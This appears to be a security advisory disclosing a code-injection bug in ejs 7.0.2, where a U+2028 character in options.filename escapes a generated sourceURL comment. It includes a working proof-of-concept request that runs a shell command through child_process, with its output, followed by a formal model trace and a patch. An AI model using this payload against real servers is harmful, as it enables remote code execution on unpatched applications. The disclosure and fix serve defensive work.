# EJS 7.0.2 lets a U+2028 line separator in options.filename break out of the generated sourceURL comment and run code

`ejs@7.0.2` (latest npm release, published 2026-10-18) JSON-stringifies `options.filename` and appends it to a `//# sourceURL=` line comment in the generated template function. `JSON.stringify` leaves U+2028 and U+2029 unescaped, and both are JavaScript line terminators, so a filename containing U+2028 ends the comment and lets the rest of the string become generated JavaScript. A hoisted function declaration in the injected text replaces the template's `escapeFn` parameter, and its code runs when the template renders. Ordinary Express `res.render` overwrites `options.filename` in `renderFile`; the issue requires an application that passes attacker-influenced `options.filename` directly to `ejs.render` or `ejs.compile`.

## The bug

The installed `ejs@7.0.2` at `lib/cjs/ejs.js:535` (and `lib/esm/ejs.js:587`) computes `sanitizedFilename = JSON.stringify(opts.filename)`. It emits that string into generated JavaScript as `__filename` at line 574, and at lines 590-592 appends it to a line comment:

```js
if (opts.compileDebug && opts.filename) {
  src = src + "\n" + "//# sourceURL=" + sanitizedFilename + "\n";
}
```

U+2028 LINE SEPARATOR and U+2029 PARAGRAPH SEPARATOR are valid JSON string contents that `JSON.stringify` does not escape, and both are JavaScript line terminators. A filename such as `x\u2028function escapeFn(x){...}//` therefore closes the `//` comment and leaves the following text as executable JavaScript in the generated template function. Because the sourceURL line comes after the template body's `return`, the proof injects a hoisted function declaration named `escapeFn`; the declaration overrides the `escapeFn` parameter and runs when `<%= 1 %>` calls it. Double quotes in the payload are backslash-escaped by `JSON.stringify` and become invalid after the comment break, so the proof uses single quotes.

A fresh exact `ejs@7.0.2` and `express@5.3.0` install was served on non-loopback `172.31.2.11:39634`. The route calls `ejs.render("<%= 1 %>", {}, { filename })` with the request's `filename` query parameter. The attacker payload returned HTTP 200 with the normal body `1` and executed `id` in the server process, writing the marker file:

```console
$ EJS_NODE_MODULES=…/node_modules node audit/repro/ejs-filename-sourceurl-code-injection.mjs
ejs=7.0.2 express listening=http://172.31.2.11:39634
request=GET /render?filename=x%E2%80%A8function%20escapeFn(x)%7Bprocess.getBuiltinModule('child_process').execSync('id%20%3E%20%2Ftmp%2Fejs-sourceurl-repro-NWvu36%2Frce-proof.txt')%3Breturn%20x%7D%2F%2F
status=200
body="1"
markerExists=true
markerContent="uid=1000(ubuntu) gid=1000(ubuntu) groups=1000(ubuntu),4(adm),24(cdrom),27(sudo),30(dip),105(lxd),987(docker)\n"
```

An exact-version OSV query for `ejs@7.0.2` returned `{}`. The package-wide OSV records are older EJS advisories fixed at 2.5.5, 3.1.7, and 3.1.10; none covers `sourceURL` filename escaping. Upstream `main` `lib/esm/ejs.js:587,647` still computes the same `JSON.stringify` value and appends it to the comment, so the issue is unpatched as of 2026-12-19. Upstream commit `3e1e0ac5308c37ac85c61d79f897050720ace49d` (2026-10-18) is the latest change to that file and only refactors tag-string building.

Preconditions and honesty: the application must pass an attacker-influenced filename as `options.filename` to `ejs.render` or `ejs.compile`. Express's EJS adapter calls `renderFile`, which overwrites `opts.filename` with its first argument at `lib/cjs/ejs.js:417`; ordinary file-based Express rendering does not reach this path through `options.filename`. The honest CVSS 3.1 score is **8.1** (`AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H`) when the filename is attacker-influenced from a request; it is much lower when only trusted server code sets the filename. The template itself can remain static and trusted.

## The model

A filename printed into a generated source comment must not become executable code. The invariant: a filename passed into EJS render options cannot execute an arbitrary command during template rendering.

```ts
let serverStarted = false;
let untrustedFilenameReachesOptions = false;
let filenameContainsLineSeparator = false;
let injectedDeclarationEmitted = false;
let injectedEscapeFnInvoked = false;
let commandExecuted = false;

export function startServer(): void {
  if (serverStarted) return;
  serverStarted = true;
}

export function passFilenameToRenderOptions(): void {
  if (!serverStarted || untrustedFilenameReachesOptions) return;
  untrustedFilenameReachesOptions = true;
}

export function embedLineSeparatorInFilename(): void {
  if (!untrustedFilenameReachesOptions || filenameContainsLineSeparator) return;
  filenameContainsLineSeparator = true;
}

export function emitSourceUrlComment(): void {
  if (!filenameContainsLineSeparator || injectedDeclarationEmitted) return;
  injectedDeclarationEmitted = true;
}

export function invokeInjectedEscapeFunction(): void {
  if (!injectedDeclarationEmitted || injectedEscapeFnInvoked) return;
  injectedEscapeFnInvoked = true;
}

export function runInjectedCommand(): void {
  if (!injectedEscapeFnInvoked || commandExecuted) return;
  commandExecuted = true;
}

export function untrustedFilenameCannotExecuteCode(): boolean {
  return !commandExecuted;
}
```

## What TLA-ts found

```text
Error: Invariant untrustedFilenameCannotExecuteCode is violated.

State 1: <Initial predicate>
/\ serverStarted = FALSE
/\ untrustedFilenameReachesOptions = FALSE
/\ filenameContainsLineSeparator = FALSE
/\ injectedDeclarationEmitted = FALSE
/\ injectedEscapeFnInvoked = FALSE
/\ commandExecuted = FALSE

State 2: <startServer>
/\ serverStarted = TRUE
/\ untrustedFilenameReachesOptions = FALSE
/\ filenameContainsLineSeparator = FALSE
/\ injectedDeclarationEmitted = FALSE
/\ injectedEscapeFnInvoked = FALSE
/\ commandExecuted = FALSE

State 3: <passFilenameToRenderOptions>
/\ serverStarted = TRUE
/\ untrustedFilenameReachesOptions = TRUE
/\ filenameContainsLineSeparator = FALSE
/\ injectedDeclarationEmitted = FALSE
/\ injectedEscapeFnInvoked = FALSE
/\ commandExecuted = FALSE

State 4: <embedLineSeparatorInFilename>
/\ serverStarted = TRUE
/\ untrustedFilenameReachesOptions = TRUE
/\ filenameContainsLineSeparator = TRUE
/\ injectedDeclarationEmitted = FALSE
/\ injectedEscapeFnInvoked = FALSE
/\ commandExecuted = FALSE

State 5: <emitSourceUrlComment>
/\ serverStarted = TRUE
/\ untrustedFilenameReachesOptions = TRUE
/\ filenameContainsLineSeparator = TRUE
/\ injectedDeclarationEmitted = TRUE
/\ injectedEscapeFnInvoked = FALSE
/\ commandExecuted = FALSE

State 6: <invokeInjectedEscapeFunction>
/\ serverStarted = TRUE
/\ untrustedFilenameReachesOptions = TRUE
/\ filenameContainsLineSeparator = TRUE
/\ injectedDeclarationEmitted = TRUE
/\ injectedEscapeFnInvoked = TRUE
/\ commandExecuted = FALSE

State 7: <runInjectedCommand>
/\ serverStarted = TRUE
/\ untrustedFilenameReachesOptions = TRUE
/\ filenameContainsLineSeparator = TRUE
/\ injectedDeclarationEmitted = TRUE
/\ injectedEscapeFnInvoked = TRUE
/\ commandExecuted = TRUE
```

## The fix

Escape U+2028 and U+2029 in the JSON-quoted filename in both the CommonJS and ESM builds before embedding it in generated JavaScript:

```diff
diff --git a/lib/cjs/ejs.js b/lib/cjs/ejs.js
index daf0ed6..b2549d2 100644
--- a/lib/cjs/ejs.js
+++ b/lib/cjs/ejs.js
@@ -532,7 +532,11 @@ Template.prototype = {
         /** @type {FunctionConstructor} */
         var ctor;
         /** @type {string} */
-        var sanitizedFilename = opts.filename ? JSON.stringify(opts.filename) : 'undefined';
+        var sanitizedFilename = opts.filename
+          ? JSON.stringify(opts.filename)
+              .replace(/\u2028/g, '\\u2028')
+              .replace(/\u2029/g, '\\u2029')
+          : 'undefined';
         if (!this.source) {
             this.generateSource();
             prepended +=
diff --git a/lib/esm/ejs.js b/lib/esm/ejs.js
index dad77e3..61979e8 100644
--- a/lib/esm/ejs.js
+++ b/lib/esm/ejs.js
@@ -584,7 +584,11 @@ Template.prototype = {
     /** @type {FunctionConstructor} */
     let ctor;
     /** @type {string} */
-    let sanitizedFilename = opts.filename ? JSON.stringify(opts.filename) : 'undefined';
+    let sanitizedFilename = opts.filename
+      ? JSON.stringify(opts.filename)
+          .replace(/\u2028/g, '\\u2028')
+          .replace(/\u2029/g, '\\u2029')
+      : 'undefined';
 
     if (!this.source) {
       this.generateSource();
```
